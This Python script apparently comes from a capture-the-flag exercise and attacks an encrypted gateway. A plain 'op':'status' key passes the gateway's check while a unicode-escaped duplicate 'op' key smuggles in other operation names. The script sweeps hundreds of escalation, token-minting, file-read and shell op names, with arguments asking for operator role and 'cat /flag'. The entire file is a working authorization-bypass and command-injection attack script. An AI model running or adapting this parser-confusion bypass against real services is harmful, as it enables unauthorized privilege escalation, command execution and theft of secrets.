#!/usr/bin/env python3
"""Session-3: sweep channel/operator/access/read op names with rich capability args
(prior big sweeps used args {}). Escaped-key duplicate op bypass: raw sees status."""
import sys, json, os, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

NAMES = [
 # channel / session switches
 "channel","set_channel","switch_channel","join_channel","open_channel","enter_channel","use_channel",
 "select_channel","change_channel","choose_channel","set_channel_mode","channel_switch","channel_set",
 "set_channel_oa","channel_oa","switch_to_oa","enter_oa","join_oa","open_oa","use_oa","select_oa",
 "to_oa","oa","ops_channel","operator_channel","set_mode","mode","set_role","switch_role","assume_role",
 "set_scope","set_access","set_level","set_typ","set_type","set_identity","identify","identity","whoami",
 "who","me","session","session_info","session_role","session_channel","session_upgrade","upgrade_session",
 # operator / access / token
 "operator_access","get_operator_access","operator_token","get_operator_token","issue_operator_token",
 "mint_operator_token","request_operator_access","request_operator","operator_login","operator_auth",
 "operator_authenticate","operator_enroll","operator_register","operator_session","operator_handshake",
 "operator_whoami","operator_info","operator_status","operator_ok","become_operator","make_operator",
 "elevate","elevate_to_operator","upgrade_to_operator","switch_to_operator","grant_operator","grant_access",
 "request_access","access_request","access","access_token","token","get_token","issue_token","mint_token",
 "create_token","sign_token","login","auth","authenticate","authorize","enroll","register_operator",
 "access_operator","operator_creds","operator_credentials","operator_secret","operator_key","operator_keys",
 "claim_operator","claim_access","redeem","redeem_operator",
 # read the box / flag
 "read_box","box_read","readbox","box","on_box","onbox","read_on_box","read_the_box","whats_on_the_box",
 "readflag","read_flag","get_flag","getflag","flag","flag_read","box_flag","boxflag","read_box_flag",
 "read_file","readfile","file_read","get_file","getfile","cat_file","catfile","view_file","show_file",
 "read","cat","ls","dir","listdir","list_files","ls_files","files","file","filesystem","fs","fs_read",
 "read_arbitrary","read_any","arbitrary_read","exec","shell","run","cmd","command","run_command",
 "execute","exec_command","system","sysinfo","hostinfo","host_info","boxinfo","box_info","box_status",
 "diagnostics","diag","inspect","dump","export","archive","telemetry_archive","read_telemetry",
 "read_archive","archive_read","query_archive","history","logs","log","env","environ","environment",
 "config","settings","secret","secrets","key","keys","vault","vault_read","secretbox","read_vault",
 "operator_read","operator_read_file","operator_box","operator_archive","operator_flag","op_read",
 "op_exec","ops_read","ops_exec","incident_read","incident_box","review_read","review_box","staff_read",
]

ARGS = {
 "channel":"oa","role":"operator","scope":"operator","access":"oa","level":"oa","typ":"operator",
 "type":"operator","as":"operator","operator":True,"user":"operator","name":"operator","who":"operator",
 "identity":"operator","principal":"operator","grant":"operator","to":"oa","target":"oa","mode":"operator",
 "path":"/flag","file":"/flag","filename":"/flag","cmd":"cat /flag","command":"cat /flag","q":"flag",
 "metric":"flag","id":"flag","key":"flag","node":"tele-a1","host":"tele-a1","data":"flag","text":"flag",
 "dir":"/","root":"/","pattern":"*",
}

def call_raw(g, pt_bytes):
    g.seq += 1
    seq = g.seq
    iv = os.urandom(12)
    out = g.key.encrypt(iv, pt_bytes, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv),
           "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    st, hd, body = g.gateway_raw(env)
    if st != 200:
        return st, body.decode(errors="replace")[:300]
    j = json.loads(body)
    if "error" in j:
        return st, json.dumps(j)
    buf = base64.b64decode(j["ct"]) + base64.b64decode(j["tag"])
    return st, g.key.decrypt(base64.b64decode(j["iv"]), buf, g.aad(j["seq"])).decode()[:400]

def main():
    g = gw.Gateway(); g.boot()
    hits = 0
    for i, name in enumerate(NAMES):
        pt = ('{"\\u006fp":"status","\\u006fp":' + json.dumps(name) + ',"args":' + json.dumps(ARGS) + '}').encode()
        # first literal op must be allowed: use plain literal "op":"status" first, escaped dup after
        pt = ('{"op":"status","\\u006fp":' + json.dumps(name) + ',"args":' + json.dumps(ARGS) + '}').encode()
        try:
            st, body = call_raw(g, pt)
        except Exception as e:
            print("EXC", name, repr(e)[:80], flush=True)
            time.sleep(1.5)
            continue
        if not (st == 400 and "bad envelope" in body):
            hits += 1
            print("HIT", name, "=>", st, body[:400], flush=True)
        time.sleep(0.5)
        if (i+1) % 25 == 0:
            print("progress", i+1, "/", len(NAMES), "hits", hits, flush=True)
    print("DONE", len(NAMES), "names, hits", hits, flush=True)

if __name__ == '__main__':
    main()
